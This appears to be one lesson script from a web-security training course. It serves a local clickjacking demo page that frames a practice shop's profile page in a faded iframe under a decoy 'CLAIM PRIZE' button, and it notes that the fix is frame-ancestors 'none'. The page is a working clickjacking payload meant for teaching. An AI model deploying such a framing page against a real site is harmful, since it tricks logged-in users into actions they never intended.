// Day 6 · Break it: VibeKart inside an invisible frame on another site (clickjacking).
// Usage: npm run attack:day06-iframe-page
import { servePage, start } from "./lib";
import { BASE_URL } from "../checks/lib/target";

start("Day 6 · VibeKart inside an iframe");
servePage(
  4100,
  `<!doctype html><h1>Click the big button to claim your prize</h1>
<button style="position:absolute;top:160px;left:40px;padding:20px;font-size:20px">CLAIM PRIZE</button>
<iframe src="${BASE_URL}/profile" style="position:absolute;top:0;left:0;width:900px;height:700px;opacity:0.3;border:0"></iframe>`,
  `Open http://localhost:4100 while logged in to VibeKart. You see VibeKart faded on top of the attacker's page.\nWith opacity 0, every "prize" click would really land on VibeKart.\nAfter the fix (frame-ancestors 'none'), the frame stays empty.`,
);
